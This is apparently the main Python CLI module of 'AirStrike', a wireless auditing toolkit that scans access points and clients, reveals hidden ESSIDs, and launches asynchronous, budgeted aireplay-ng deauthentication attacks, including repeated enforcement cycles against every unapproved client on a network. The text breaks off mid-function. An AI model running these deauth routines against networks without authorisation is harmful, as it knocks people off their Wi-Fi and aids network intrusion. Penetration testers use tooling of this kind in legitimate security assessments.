#!/usr/bin/env python3
"""
AirStrike - Kali Linux Wireless Security Auditing Toolkit
Main entry point and CLI application.
"""

import sys
import os
import argparse
import logging
import shutil
import time
import threading
from pathlib import Path
from typing import Optional, List, Tuple

from rich.console import Console
from rich.live import Live
from rich.text import Text

from airstrike.core.tool_detection import detect_tools, ToolDetector
from airstrike.core.process_manager import ProcessManager
from airstrike.core.interface import InterfaceManager, WirelessInterface
from airstrike.core.monitor_mode import MonitorModeManager
from airstrike.core.network_scanner import NetworkScanner
from airstrike.core.client_scanner import ClientScanner
from airstrike.core.packet_capture import PacketCaptureManager
from airstrike.core.packet_analyzer import PacketAnalyzer
from airstrike.core.selection_parser import SelectionParser, parse_show_command
from airstrike.core.monitor_command import MonitorCommand, parse_monitor_command
from airstrike.core.client_monitor import ClientMonitor, MODE_LABELS, STATUS_UNAPPROVED
from airstrike.core.cleanup import setup_signals, run_cleanup
from airstrike.core.essid_reveal import (
    DEFAULT_OBSERVATION_SECONDS,
    FOLLOWUP_DURATIONS,
    EssidReport,
    EssidRevealManager,
)
from airstrike.core.essid_capture import check_capture_capability

from airstrike.ui.banner import print_banner, print_section_header, print_status
from airstrike.ui.network_table import NetworkTable
from airstrike.ui.client_table import ClientTable
from airstrike.ui.monitor_table import ClientMonitorTable
from airstrike.ui.host_table import HostTable
from airstrike.ui.essid_panel import EssidRevealPanel
from airstrike.ui.prompts import AirStrikePrompts

from airstrike.parsers.airodump_parser import Network, Client

# Client monitoring: how long to wait for the first client detections
# before offering the initial deauth burst (airodump CSV writes every 2s)
MONITOR_INITIAL_DETECTION_TRIES = 3
MONITOR_DETECTION_WAIT_SECONDS = 2.0
# Client monitoring: seconds between deauth enforcement cycles
MONITOR_ENFORCE_INTERVAL_SECONDS = 10.0


def share_deauth_budget(
    macs: List[str], remaining: int
) -> Tuple[List[Tuple[str, int]], int]:
    """Share a remaining deauth packet budget among the given clients.

    200 packets for 3 clients -> 66 each (integer division); the
    remainder stays in the budget for re-sharing as clients join or
    drop. When fewer packets remain than there are clients, 1 packet
    goes to each of the first ``remaining`` clients so the budget is
    never stranded.

    Returns (targets, packets_used) where targets is a list of
    (client_mac, packet_count) pairs.
    """
    per_client = remaining // len(macs)
    if per_client > 0:
        targets = [(mac, per_client) for mac in macs]
        used = per_client * len(macs)
    else:
        targets = [(mac, 1) for mac in macs[:remaining]]
        used = remaining
    return targets, used


# Setup logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)


class AirStrikeApp:
    """Main AirStrike application."""

    def __init__(self, console: Console = None):
        self.console = console or Console()
        self.prompts = AirStrikePrompts(self.console)
        
        # Core components
        self.tool_detector: Optional[ToolDetector] = None
        self.process_manager: Optional[ProcessManager] = None
        self.interface_manager: Optional[InterfaceManager] = None
        self.monitor_manager: Optional[MonitorModeManager] = None
        self.network_scanner: Optional[NetworkScanner] = None
        self.client_scanner: Optional[ClientScanner] = None
        self.packet_capture: Optional[PacketCaptureManager] = None
        self.packet_analyzer: Optional[PacketAnalyzer] = None
        
        # UI components
        self.network_table = NetworkTable(self.console)
        self.client_table = ClientTable(self.console)
        self.host_table = HostTable(self.console)
        self.essid_panel = EssidRevealPanel(self.console)
        
        # State
        self.selected_interface: Optional[WirelessInterface] = None
        self.monitor_interface: Optional[str] = None
        self.selected_network: Optional[Network] = None
        self.pending_monitor_command: Optional[MonitorCommand] = None
        self.kill_conflicts: bool = False
        self._client_refresh_running: bool = False
        self._client_refresh_thread: Optional[threading.Thread] = None
        self._monitor_refresh_running: bool = False
        self._monitor_refresh_thread: Optional[threading.Thread] = None
        self._host_refresh_running: bool = False
        self._host_refresh_thread: Optional[threading.Thread] = None

    def initialize(self) -> bool:
        """Initialize all components."""
        print_banner(self.console)
        
        # Check root privileges
        if os.geteuid() != 0:
            self.prompts.show_error("AirStrike requires root privileges. Run with sudo.")
            return False

        # Detect tools
        self.console.print("[cyan]Detecting wireless tools...[/cyan]")
        self.tool_detector = detect_tools()
        
        if not self.tool_detector.all_available():
            missing = self.tool_detector.get_missing_tools()
            self.prompts.show_error(f"Missing required tools: {', '.join(missing)}")
            self.console.print(self.tool_detector.get_install_guidance())
            return False
        
        self.console.print("[green]✓[/green] All required tools detected")
        self.console.print(self.tool_detector.get_summary())
        self.console.print()

        # Initialize core components
        self.process_manager = ProcessManager()
        self.interface_manager = InterfaceManager(self.process_manager)
        self.monitor_manager = MonitorModeManager(self.process_manager)
        self.network_scanner = NetworkScanner(self.process_manager)
        self.client_scanner = ClientScanner(self.process_manager, self.network_scanner)
        self.packet_capture = PacketCaptureManager(self.process_manager)
        self.packet_analyzer = PacketAnalyzer()

        # Setup signal handlers
        setup_signals()
        
        return True

    def detect_interfaces(self) -> List[WirelessInterface]:
        """Detect wireless interfaces."""
        self.console.print("[cyan]Detecting wireless interfaces...[/cyan]")
        interfaces = self.interface_manager.get_wireless_interfaces()
        
        if not interfaces:
            self.prompts.show_error("No wireless interfaces found")
            return []
        
        for iface in interfaces:
            status = "✓" if iface.monitor_mode_supported else "✗"
            self.console.print(f"  {status} {iface.name:10s} {iface.driver:15s} {iface.chipset:20s} Mode: {iface.current_mode}")
        
        return interfaces

    def select_and_setup_interface(self, interfaces: List[WirelessInterface], auto_confirm: bool = False) -> bool:
        """Select interface and setup monitor mode.
        
        Args:
            interfaces: List of available wireless interfaces
            auto_confirm: If True, skip confirmation prompts (used when interface explicitly provided)
        """
        self.selected_interface = self.prompts.select_interface(interfaces)
        if not self.selected_interface:
            return False

        # Check for conflicting processes if --kill flag
        if self.kill_conflicts:
            self.console.print("[cyan]Checking for conflicting processes...[/cyan]")
            result = self.monitor_manager.check_kill(confirm=False)
            if result.processes_killed:
                if not auto_confirm and not self.prompts.confirm_kill_processes(result.processes_killed):
                    return False
                result = self.monitor_manager.check_kill(confirm=False)

        # Start monitor mode
        if not auto_confirm and not self.prompts.confirm_monitor_mode(self.selected_interface.name):
            return False

        self.console.print(f"[cyan]Starting monitor mode on {self.selected_interface.name}...[/cyan]")
        result = self.monitor_manager.start_monitor_mode(
            self.selected_interface.name,
            kill_conflicts=self.kill_conflicts
        )

        if not result.success:
            self.prompts.show_error(f"Failed to start monitor mode: {result.message}")
            return False

        self.monitor_interface = result.monitor_interface
        self.prompts.show_success(f"Monitor mode enabled on {self.monitor_interface}")

        # Verify monitor mode
        if not self.monitor_manager.verify_monitor_mode(self.monitor_interface):
            self.prompts.show_warning("Could not verify monitor mode, but continuing...")

        return True

    def setup_interface_direct(self, interface_name: str, auto_confirm: bool = True) -> bool:
        """Setup a specific interface directly (bypassing selection prompt).
        
        Args:
            interface_name: Name of the interface (e.g., 'wlan0' or 'wlan0mon')
            auto_confirm: If True, skip all confirmation prompts
            
        Returns:
            True if monitor mode was successfully enabled
        """
        # Get the interface object
        iface = self.interface_manager.get_interface_by_name(interface_name)
        if not iface:
            self.prompts.show_error(f"Interface {interface_name} not found")
            return False
        
        self.selected_interface = iface
        
        # Check for conflicting processes if --kill flag
        if self.kill_conflicts:
            self.console.print("[cyan]Checking for conflicting processes...[/cyan]")
            result = self.monitor_manager.check_kill(confirm=False)
            if result.processes_killed:
                if not auto_confirm and not self.prompts.confirm_kill_processes(result.processes_killed):
                    return False
                result = self.monitor_manager.check_kill(confirm=False)

        # If already in monitor mode, use it directly
        if iface.current_mode == 'monitor':
            self.monitor_interface = iface.name
            self.prompts.show_success(f"Interface {iface.name} already in monitor mode")
            return True

        # Start monitor mode
        if not auto_confirm and not self.prompts.confirm_monitor_mode(iface.name):
            return False

        self.console.print(f"[cyan]Starting monitor mode on {iface.name}...[/cyan]")
        result = self.monitor_manager.start_monitor_mode(
            iface.name,
            kill_conflicts=self.kill_conflicts
        )

        if not result.success:
            self.prompts.show_error(f"Failed to start monitor mode: {result.message}")
            return False

        self.monitor_interface = result.monitor_interface
        self.prompts.show_success(f"Monitor mode enabled on {self.monitor_interface}")

        # Verify monitor mode
        if not self.monitor_manager.verify_monitor_mode(self.monitor_interface):
            self.prompts.show_warning("Could not verify monitor mode, but continuing...")

        return True

    def _stop_live_scan(self) -> None:
        """Stop live scan, refresh thread, and airodump process (idempotent)."""
        self._running_refresh = False
        if hasattr(self, '_refresh_thread'):
            self._refresh_thread.join(timeout=2.0)
        self.network_table.stop_live()
        self.network_scanner.stop_scan()

    def run_network_discovery(self, write_output: Optional[Path] = None, channel: Optional[int] = None) -> bool:
        """Run network discovery phase."""
        print_section_header(self.console, "NETWORK DISCOVERY", f"Interface: {self.monitor_interface}")

        # Setup UI
        self.network_table.set_interface_info(self.monitor_interface, "MONITOR")
        
        # Determine channels to scan
        channels = [channel] if channel else None
        channel_hop = channel is None
        
        # Start scan (no callback needed - background thread handles updates)
        try:
            session = self.network_scanner.start_scan(
                interface=self.monitor_interface,
                channel_hop=channel_hop,
                channels=channels,
                update_callback=None,
                write_output=write_output,
            )
        except Exception as e:
            self.prompts.show_error(f"Failed to start scan: {e}")
            return False

        # Start live display
        self.network_table.start_live(refresh_rate=2.0)

        # Start background refresh thread
        self._running_refresh = True
        def refresh_loop():
            while self._running_refresh:
                networks, _ = self.network_scanner.refresh()
                self.network_table.update_networks(networks)
                time.sleep(0.5)  # matches airodump-ng --write-interval 1 (refresh more frequently)
        
        import threading
        self._refresh_thread = threading.Thread(target=refresh_loop, daemon=True)
        self._refresh_thread.start()

        scan_active = True  # True = scan running; False = stopped by Ctrl+C

        try:
            # Wait for user selection
            while True:
                self.network_table.print_selection_prompt()
                
                # Refresh data only while scan is active
                if scan_active:
                    networks, _ = self.network_scanner.refresh()
                    self.network_table.update_networks(networks)
                
                try:
                    choice = self.prompts.get_input("", default="")
                except EOFError:
                    # Ctrl+D = quit entirely
                    break
                except KeyboardInterrupt:
                    # Ctrl+C handling
                    if scan_active:
                        # First Ctrl+C: stop scan, freeze table, re-prompt
                        self.prompts.show_info("Scan stopped. Enter a network ID from the table above (or 'q' to quit).")
                        self._stop_live_scan()
                        scan_active = False
                        continue
                    else:
                        # Second Ctrl+C: quit discovery
                        break
                
                if choice.lower() in ('q', 'quit', 'exit'):
                    break
                
                # Empty input just refreshes the live table (don't error)
                if choice == '':
                    continue
                
                # Handle -show at network level (AP-centered ESSID reveal)
                # Works even while scan is active or frozen
                if self.handle_show_command(choice):
                    continue
                
                # Handle AP client-monitoring syntax, e.g.
                # '2[1000] --protect AA:BB:CC:DD:EE:FF 11:22:33:44:55:66'.
                # Plain '<ID>' returns None here and is handled below unchanged.
                monitor_cmd = parse_monitor_command(choice)
                if monitor_cmd is not None:
                    if not monitor_cmd.valid:
                        # Never fall back to ordinary selection on invalid
                        # monitoring syntax.
                        self.prompts.show_error(monitor_cmd.error)
                        continue
                    network = self.network_scanner.parser.get_network_by_id(
                        monitor_cmd.network_index
                    )
                    if not network:
                        self.prompts.show_error("Invalid network ID")
                        continue
                    self.selected_network = network
                    self.network_table.set_selected(monitor_cmd.network_index)
                    self.network_table.print_network_details(network)
                    
                    if self.prompts.confirm_action(
                        f"Select {network.display_essid} ({network.bssid}) and start client monitoring?"
                    ):
                        self.pending_monitor_command = monitor_cmd
                        break
                    self.selected_network = None
                    continue
                
                try:
                    network_id = int(choice)
                    network = self.network_scanner.parser.get_network_by_id(network_id)
                    if network:
                        self.selected_network = network
                        self.network_table.set_selected(network_id)
                        self.network_table.print_network_details(network)
                        
                        if self.prompts.confirm_action(f"Select {network.display_essid} ({network.bssid})?"):
                            break
                    else:
                        self.prompts.show_error("Invalid network ID")
                except ValueError:
                    self.prompts.show_error("Please enter a number or '-show'")
                    
        finally:
            # Ensure scan is stopped
            if scan_active:
                self._stop_live_scan()

        return self.selected_network is not None

    def run_client_discovery(self) -> bool:
        """Run client discovery for selected network."""
        if not self.selected_network:
            return False

        print_section_header(self.console, "CLIENT DISCOVERY", 
                           f"Target: {self.selected_network.display_essid} ({self.selected_network.bssid})")

        self.client_table.set_target_network(self.selected_network)

        def update_callback(clients: List[Client]):
            self.client_table.update_clients(clients)

        try:
            session = self.client_scanner.start_client_scan(
                network=self.selected_network,
                interface=self.monitor_interface,
                update_callback=update_callback,
            )
        except Exception as e:
            self.prompts.show_error(f"Failed to start client scan: {e}")
            return False

        # Start live display
        self.client_table.start_live(refresh_rate=2.0)

        # Start background refresh thread
        self._client_refresh_running = True
        def client_refresh_loop():
            while self._client_refresh_running:
                clients = self.client_scanner.refresh()
                self.client_table.update_clients(clients)
                time.sleep(1.0)
        
        import threading
        self._client_refresh_thread = threading.Thread(target=client_refresh_loop, daemon=True)
        self._client_refresh_thread.start()

        scan_active = True  # True = scan running; False = stopped by Ctrl+C

        try:
            # Wait for user selection
            while True:
                self.client_table.print_selection_prompt(multi=True)
                
                # Refresh data only while scan is active (background thread handles updates)
                if scan_active:
                    clients = self.client_scanner.refresh()
                    self.client_table.update_clients(clients)
                
                try:
                    choice = self.prompts.get_input("", default="")
                except EOFError:
                    # Ctrl+D = quit entirely
                    break
                except KeyboardInterrupt:
                    # Ctrl+C handling
                    if scan_active:
                        # First Ctrl+C: stop scan, freeze table, re-prompt
                        self.prompts.show_info("Scan stopped. Enter client ID(s) from the table above (or 'q' to quit).")
                        self._stop_client_live_scan()
                        scan_active = False
                        continue
                    else:
                        # Second Ctrl+C: quit discovery
                        break
                
                if choice.lower() in ('q', 'quit', 'exit'):
                    break
                
                # Empty input just refreshes (don't quit)
                if choice == '':
                    continue
                
                # Use frozen client table data (works after scan stops)
                clients = list(self.client_table.clients)

                if not clients:
                    self.prompts.show_info("No clients found yet. Waiting...")
                    continue
                
                from airstrike.core.selection_parser import SelectionParser
                parser = SelectionParser(max_index=len(clients))
                result = parser.parse_client_selection(choice, len(clients))
                
                if result.valid:
                    self.client_table.print_confirmation(result, 
                        lambda idx: next((c.station_mac for c in clients if c.client_id == idx), f"Client {idx}"))
                    
                    if self.prompts.confirm_action("Proceed with passive analysis on selected clients?"):
                        self.run_passive_analysis(result, clients)
                        break
                else:
                    self.prompts.show_error(result.error)
                    
        finally:
            # Ensure scan is stopped
            if scan_active:
                self._stop_client_live_scan()
            else:
                self._stop_client_live_scan()

        return True

    def _stop_client_live_scan(self) -> None:
        """Stop client live scan, refresh thread, and airodump process (idempotent)."""
        self._client_refresh_running = False
        if hasattr(self, '_client_refresh_thread'):
            self._client_refresh_thread.join(timeout=2.0)
        self.client_table.stop_live()
        self.client_scanner.stop_client_scan()

    def _stop_monitor_live_scan(self) -> None:
        """Stop monitoring live view, refresh thread, and airodump process (idempotent).

        Only stops processes started by this monitoring operation.
        """
        self._monitor_refresh_running = False
        if hasattr(self, '_monitor_refresh_thread'):
            self._monitor_refresh_thread.join(timeout=2.0)
        monitor_table = getattr(self, '_monitor_table', None)
        if monitor_table is not None:
            monitor_table.stop_live()
        self.client_scanner.stop_client_scan()

    def run_client_monitoring(self, cmd: MonitorCommand) -> None:
        """Run the passive AP client-monitoring session for a parsed command.

        Modes:
          - all:     every detected client is UNAPPROVED
          - protect: listed MACs PROTECTED, all others UNAPPROVED
          - deauth:  listed MACs TARGET, all others APPROVED

        The packet count is the deauth budget for the whole session. After
        one confirmation the budget is shared among the unapproved clients
        (rounded down to whole packets per client, remainder kept for
        re-sharing) and transmitted purely asynchronously. While
        enforcement is active the remaining budget is re-shared in cycles
        as clients join or drop offline, and sending stops once the budget
        is exhausted. Protected clients are never attacked.
        """
        network = self.selected_network
        if not network:
            self.prompts.show_error("No network selected")
            return

        print_section_header(
            self.console, "CLIENT MONITORING",
            f"Target: {network.display_essid} ({network.bssid})",
        )

        self.prompts.show_info(
            f"Mode: {MODE_LABELS.get(cmd.mode, cmd.mode)}   "
            f"Deauth budget: {cmd.packet_count} packet(s) (asynchronous, "
            f"shared among unapproved clients)"
        )
        if cmd.macs:
            kind = "Protected" if cmd.mode == "protect" else "Target"
            for mac in cmd.macs:
                self.prompts.show_info(f"{kind} MAC: {mac}")

        monitor = ClientMonitor(mode=cmd.mode, macs=cmd.macs)
        monitor_table = ClientMonitorTable(self.console)
        monitor_table.set_session(network, cmd.mode, cmd.packet_count)
        self._monitor_table = monitor_table

        # Deauth budget state for this session
        self._monitor_deauth_remaining = cmd.packet_count
        self._monitor_enforcement_running = False
        self._monitor_enforcement_thread = None

        def unapproved_macs() -> List[str]:
            """MACs eligible for deauth right now.

            Deauth mode: the explicitly listed targets. All/protect modes:
            currently active unapproved clients — offline clients have
            stopped joining and release their share, and protected clients
            are never attacked.
            """
            if cmd.mode == "deauth":
                return list(cmd.macs)
            return [
                entry.client.station_mac
                for entry in monitor.get_entries()
                if entry.status == STATUS_UNAPPROVED
            ]

        def send_budget_deauth(macs: List[str], trigger: str) -> bool:
            """Transmit the next budget share to the given MACs."""
            if not macs or self._monitor_deauth_remaining <= 0:
                return False
            targets, used = share_deauth_budget(
                macs, self._monitor_deauth_remaining
            )
            self._monitor_deauth_remaining -= used
            monitor_table.add_deauth_sent(used)
            self.prompts.show_info(
                f"Deauth ({trigger}): {used} packet(s) — "
                + ", ".join(f"{mac} x{count}" for mac, count in targets)
                + f" — {self._monitor_deauth_remaining} left in budget"
            )
            self._send_monitor_deauth(targets)
            if self._monitor_deauth_remaining <= 0:
                self.prompts.show_success(
                    f"Deauth budget complete — all {cmd.packet_count} "
                    f"packets transmitted"
                )
            return True

        def enforcement_loop():
            """Continuously re-share the remaining budget among the
            clients that are still trying to join, until it is exhausted."""
            while self._monitor_deauth_remaining > 0:
                if not self._monitor_enforcement_running:
                    break
                macs = unapproved_macs()
                if not macs:
                    # Nobody to attack yet — keep listening for clients
                    time.sleep(1.0)
                    continue
                try:
                    send_budget_deauth(macs, "enforce")
                except Exception as e:
                    self.prompts.show_warning(f"Enforcement cycle failed: {e}")
                    break
                if self._monitor_deauth_remaining <= 0:
                    break
                time.sleep(MONITOR_ENFORCE_INTERVAL_SECONDS)
            self._monitor_enforcement_running = False
            monitor_table.set_enforcement(False)

        def update_callback(clients: List[Client]):
            monitor_table.update_entries(monitor.update(clients), monitor.counters())

        try:
            session = self.client_scanner.start_client_scan(
                network=network,
                interface=self.monitor_interface,
                update_callback=update_callback,
            )
        except Exception as e:
            self.prompts.show_error(f"Failed to start client scan: {e}")
            return

        # Start live display and background refresh thread (reuses the same
        # locked airodump process as client discovery - no extra subprocesses)
        monitor_table.start_live(refresh_rate=2.0)

        self._monitor_refresh_running = True
        def monitor_refresh_loop():
            while self._monitor_refresh_running:
                clients = self.client_scanner.refresh()
                monitor_table.update_entries(monitor.update(clients), monitor.counters())
                time.sleep(1.0)

        self._monitor_refresh_thread = threading.Thread(target=monitor_refresh_loop, daemon=True)
        self._monitor_refresh_thread.start()

        scan_active = True  # True = scan running; False = stopped by Ctrl+C

        try:
            # All/protect modes: wait briefly for the first clients to be
            # detected so the first enforcement cycle has targets.
            if cmd.mode != "deauth":
                for _ in range(MONITOR_INITIAL_DETECTION_TRIES):
                    if unapproved_macs():
                        break
                    time.sleep(MONITOR_DETECTION_WAIT_SECONDS)
                    monitor_table.update_entries(
                        monitor.update(self.client_scanner.refresh()),
                        monitor.counters(),
                    )

            # One confirmation enables continuous asynchronous enforcement:
            # the budget is shared among the unapproved clients and
            # re-shared in cycles as clients join or drop, until exhausted.
            # The live table is paused while asking so the question and the
            # typed answer are clearly visible instead of being redrawn over.
            monitor_table.stop_live()
            self.prompts.show_info(
                f"Deauth budget: {cmd.packet_count} packet(s) total — shared "
                f"among unapproved client(s) and re-shared as clients join "
                f"or drop, until the budget is used up. Transmission is "
                f"asynchronous."
            )
            enable_deauth = None
            try:
                enable_deauth = self.prompts.confirm_action(
                    "Enable deauth enforcement?"
                )
            except (KeyboardInterrupt, EOFError):
                # Ctrl+C/Ctrl+D at the offer: skip the deauth, keep monitoring
                self.prompts.show_info(
                    f"Deauth not enabled (budget untouched at 0/"
                    f"{cmd.packet_count}) — monitoring continues; "
                    f"press 'd' to send manually."
                )
            if enable_deauth:
                self.prompts.show_success(
                    f"Deauth enabled — {cmd.packet_count} packet(s) will be "
                    f"shared among unapproved clients automatically"
                )
                # First cycle runs inline so transmission starts
                # immediately; further cycles re-share the remaining
                # budget in the background.
                macs = unapproved_macs()
                if macs:
                    send_budget_deauth(macs, "enforce")
                if self._monitor_deauth_remaining > 0:
                    monitor_table.set_enforcement(True)
                    self._monitor_enforcement_running = True
                    self._monitor_enforcement_thread = threading.Thread(
                        target=enforcement_loop, daemon=True
                    )
                    self._monitor_enforcement_thread.start()
                else:
                    monitor_table.set_enforcement(False)
            elif enable_deauth is False:
                self.prompts.show_info(
                    "Deauth disabled — monitoring continues; press 'd' to send manually."
                )
            monitor_table.start_live(refresh_rate=2.0)

            while True:
                try:
                    choice = self.prompts.get_input(
                        monitor_table.session_hint(), default=""
                    )
                except EOFError:
                    # Ctrl+D = end the monitoring session
                    break
                except KeyboardInterrupt:
                    # Ctrl+C handling
                    if scan_active:
                        # First Ctrl+C: stop scan, freeze table, re-prompt
                        self.prompts.show_info(
                            "Scan stopped. Table frozen. Enter to refresh, or 'q' to quit."
                        )
                        self._stop_monitor_live_scan()
                        scan_active = False
                        continue
                    else:
                        # Second Ctrl+C: end the monitoring session
                        break

                choice = choice.strip().lower()
                if choice in ('q', 'quit', 'exit'):
                    break

                if choice == 'd':
                    if self._monitor_enforcement_running:
                        self.prompts.show_info(
                            "Continuous enforcement active — the remaining "
                            "budget is shared automatically."
                        )
                        continue
                    if self._monitor_deauth_remaining <= 0:
                        self.prompts.show_info(
                            "Deauth budget exhausted — all packets transmitted."
                        )
                        continue
                    macs = unapproved_macs()
                    if not macs:
                        self.prompts.show_info(
                            "No unapproved clients detected yet — nothing to send."
                        )
                        continue
                    if self.prompts.confirm_action(
                        f"Transmit the remaining {self._monitor_deauth_remaining} "
                        f"deauth packet(s), shared among {len(macs)} client(s)?"
                    ):
                        send_budget_deauth(macs, "manual")
                    continue

                # Empty input (or anything else) just refreshes via the
                # background thread and live display
        finally:
            # Stop enforcement, ensure scan is stopped and terminal state
            # restored
            self._monitor_enforcement_running = False
            if self._monitor_enforcement_thread is not None:
                self._monitor_enforcement_thread.join(timeout=1.0)
            self._stop_monitor_live_scan()
            self.pending_monitor_command = None

        self.prompts.show_info("Client monitoring stopped")

    def _run_monitor_deauth_async(self, targets) -> None:
        """Run deauth attacks on all targets simultaneously (parallel
        aireplay-ng processes) without taking over the console.

        Unlike :meth:`_run_deauth_async` there is no Live status panel,
        so this is safe to call while the monitoring live display is
        active. Each attack's completion is reported through the normal
        prompt messages.
        """
        import subprocess
        import threading

        processes = []
        for client_mac, count in targets:
            self.prompts.show_info(
                f"Launching deauth attack on {client_mac} ({count} packets)..."
            )
            try:
                process = subprocess.Popen(
                    self._build_deauth_args(client_mac, count),
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0,
                )
                processes.append((client_mac, process))
            except FileNotFoundError:
                self.prompts.show_error(
                    "aireplay-ng not found. Install aircrack-ng package."
                )
                for _, proc in processes:
                    proc.terminate()
                return
            except Exception as e:
                self.prompts.show_error(
                    f"Error launching aireplay-ng for {client_mac}: {e}"
                )

        def _run_one(client_mac: str, proc) -> None:
            try:
                returncode, _lines = self._stream_deauth_output(
                    proc, stream=False, on_progress=lambda message: None
                )
            except Exception as e:
                returncode = -1
            if returncode == 0:
                self.prompts.show_success(f"Deauth attack on {client_mac} completed")
            else:
                self.prompts.show_error(
                    f"Deauth attack on {client_mac} failed (exit code: {returncode})"
                )

        threads = [
            threading.Thread(target=_run_one, args=(client_mac, proc), daemon=True)
            for client_mac, proc in processes
        ]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

    def _choose_attack_mode(self, num_targets: int) -> bool:
        """Ask sync/async when several targets are attacked at once.

        Returns True for asynchronous (simultaneous) attacks. Mirrors the
        choice offered by the existing deauthentication attack flow; a
        single target always runs synchronously and Ctrl+C/Ctrl+D at the
        prompt falls back to the synchronous default.
        """
        if num_targets <= 1:
            return False
        self.console.print()
        self.prompts.show_info(
            f"{num_targets} targets selected. Choose attack mode:"
        )
        self.console.print("  [cyan]1.[/cyan] Synchronous — one client at a time (sequential)")
        self.console.print("  [cyan]2.[/cyan] Asynchronous — all clients attacked simultaneously")
        try:
            answer = self.prompts.get_input("Attack mode", default="1").strip()
        except (KeyboardInterrupt, EOFError):
            self.prompts.show_info("No choice made — using synchronous mode.")
            return False
        if answer == "2":
            return True
        return False

    def _send_monitor_deauth(self, targets: List[Tuple[str, int]]) -> None:
        """Send one user-confirmed burst of deauth frames to the target MACs.

        Reuses the existing aireplay-ng attack functions; the number of
        frames per target comes from the parsed packet-count setting.
        ``targets`` is a list of (client_mac, packet_count) pairs.
        """
        if not self.selected_network:
            self.prompts.show_error("No network selected")
            return

        self.prompts.show_info(f"Target BSSID: {self.selected_network.bssid}")
        self.prompts.show_info(f"Channel: {self.selected_network.channel}")

        # Ensure we're on the right channel
        import subprocess
        try:
            subprocess.run(
                ["iw", "dev", self.monitor_interface, "set", "channel",
                 str(self.selected_network.channel)],
                check=True, capture_output=True,
            )
        except subprocess.CalledProcessError as e:
            self.prompts.show_warning(f"Failed to set channel: {e}")

        # Monitoring deauth is purely asynchronous: all targets are
        # attacked simultaneously.
        self._run_monitor_deauth_async(targets)

    def handle_show_command(self, raw_input: str) -> bool:
        """Handle explicit ESSID reveal command entered at network or client prompt.

        Returns True when the input was an ESSID reveal command (handled or
        rejected), False when it is an ordinary selection.
        """
        command = parse_show_command(raw_input)
        if command is None:
            return False

        if not command.valid:
            self.prompts.show_error(command.error)
            return True

        if command.network_index is not None:
            network = self.network_scanner.parser.get_network_by_id(command.network_index)
            if not network:
                self.prompts.show_error(f"Invalid network ID: {command.network_index}")
                return True
            self.selected_network = network
            if hasattr(self, "network_table") and self.network_table:
                self.network_table.set_selected(command.network_index)

        target = self.selected_network
        if target is None:
            self.prompts.show_error(
                "Select a network before starting ESSID reveal (e.g. '5-show')."
            )
            return True

        # AP-centered mode only: network-wide passive discovery
        self._dispatch_essid_reveal()
        return True

    def _dispatch_essid_reveal(self) -> Optional[EssidReport]:
        """Run the AP-centered reveal workflow with the normal live table paused.

        Pausing prevents two Rich live displays from writing over each other
        and does not alter the scanners or their background refresh.
        """
        # Pause whichever table is currently live (network or client)
        network_table = getattr(self, "network_table", None)
        client_table = getattr(self, "client_table", None)
        
        network_paused = bool(network_table is not None and getattr(network_table, "is_live", False))
        client_paused = bool(client_table is not None and getattr(client_table, "is_live", False))
        
        if network_paused:
            network_table.stop_live()
        if client_paused:
            client_table.stop_live()
        try:
            return self.run_essid_reveal()
        finally:
            if network_paused and getattr(self, "_running_refresh", False):
                network_table.start_live(refresh_rate=2.0)
            if client_paused and getattr(self, "_client_refresh_running", False):
                client_table.start_live(refresh_rate=2.0)

    def run_essid_reveal(self) -> Optional[EssidReport]:
        """Run the AP-centered passive ESSID discovery workflow.

        Examines evidence from all clients associated with the selected AP.
        """
        target = self.selected_network
        if target is None:
            self.prompts.show_error("No network is selected.")
            return None
        if not self.monitor_interface:
            self.prompts.show_error("No monitor-mode interface is available.")
            return None

        capture_ok, capture_reason = check_capture_capability(
            self.monitor_interface, self.monitor_manager
        )
        if not capture_ok:
            self.prompts.show_error(
                f"Passive ESSID capture is unavailable: {capture_reason}"
            )
            self.prompts.show_info(
                "Normal Wi-Fi listing and client discovery remain unaffected."
            )
            return None

        print_section_header(
            self.console,
            "ESSID REVEAL",
            f"Target: {target.display_essid} ({target.bssid})",
        )
        self.essid_panel.show_intro(target)

        manager = EssidRevealManager(target)

        def channel_setter(channel: int) -> bool:
            if not channel:
                return True
            try:
                result = self.process_manager.run_command(
                    [
                        "iw", "dev", self.monitor_interface,
                        "set", "channel", str(channel),
                    ],
                    timeout=10,
                )
                if result.returncode not in (0, None):
                    self.prompts.show_warning(
                        f"Could not lock channel {channel}: "
                        f"{(result.stderr or '').strip()}"
                    )
                    return False
                return True
            except Exception as exc:
                self.prompts.show_warning(
                    f"Could not lock channel {channel}: {exc}"
                )
                return False

        started, message = manager.start_capture(
            self.monitor_interface, channel_setter=channel_setter
        )
        if not started:
            self.prompts.show_error(message)
            self.prompts.show_info(
                "ESSID reveal was not started; existing scanner state is unchanged."
            )
            return None

        self.prompts.show_success(message)
        try:
            self.essid_panel.observe(manager, DEFAULT_OBSERVATION_SECONDS)

            while True:
                action = self.essid_panel.show_followup_menu()

                if action == "6":
                    break

                if action == "d":
                    self.essid_panel.show_details(manager)
                    continue

                if action == "5":
                    essid = self.essid_panel.ask_router_essid()
                    if essid is not None:
                        try:
                            manager.engine.add_administrator_verification(essid)
                        except ValueError as exc:
                            self.prompts.show_error(str(exc))
                        else:
                            self.prompts.show_success(
                                "Administrator-verified ESSID recorded. This is "
                                "router configuration evidence, not frame evidence."
                            )
                            self.essid_panel.print_result_summary(manager)
                    continue

                if action in ("1", "2", "3", "4"):
                    duration = FOLLOWUP_DURATIONS.get(int(action))
                    self.essid_panel.observe(manager, duration)
                    continue

                if action == "7":
                    # Deauthenticate clients to force ESSID reveal
                    clients_observed = manager.engine.get_clients_observed()
                    if not clients_observed:
                        self.prompts.show_error("No clients observed to deauthenticate. Run passive observation first.")
                        continue
                    if self.essid_panel.confirm_deauth(len(clients_observed)):
                        success, message = manager.deauth_clients(
                            self.monitor_interface,
                            self.process_manager,
                            channel_setter=lambda ch: self.process_manager.run_command(
                                ["iw", "dev", self.monitor_interface, "set", "channel", str(ch)],
                                timeout=10,
                            ).returncode == 0,
                        )
                        if success:
                            self.prompts.show_success(message)
                            # Brief observation after deauth to catch reconnection frames
                            self.essid_panel.observe(manager, DEFAULT_OBSERVATION_SECONDS)
                        else:
                            self.prompts.show_error(message)
                    else:
                        self.prompts.show_info("Deauthentication attack cancelled.")
                    continue

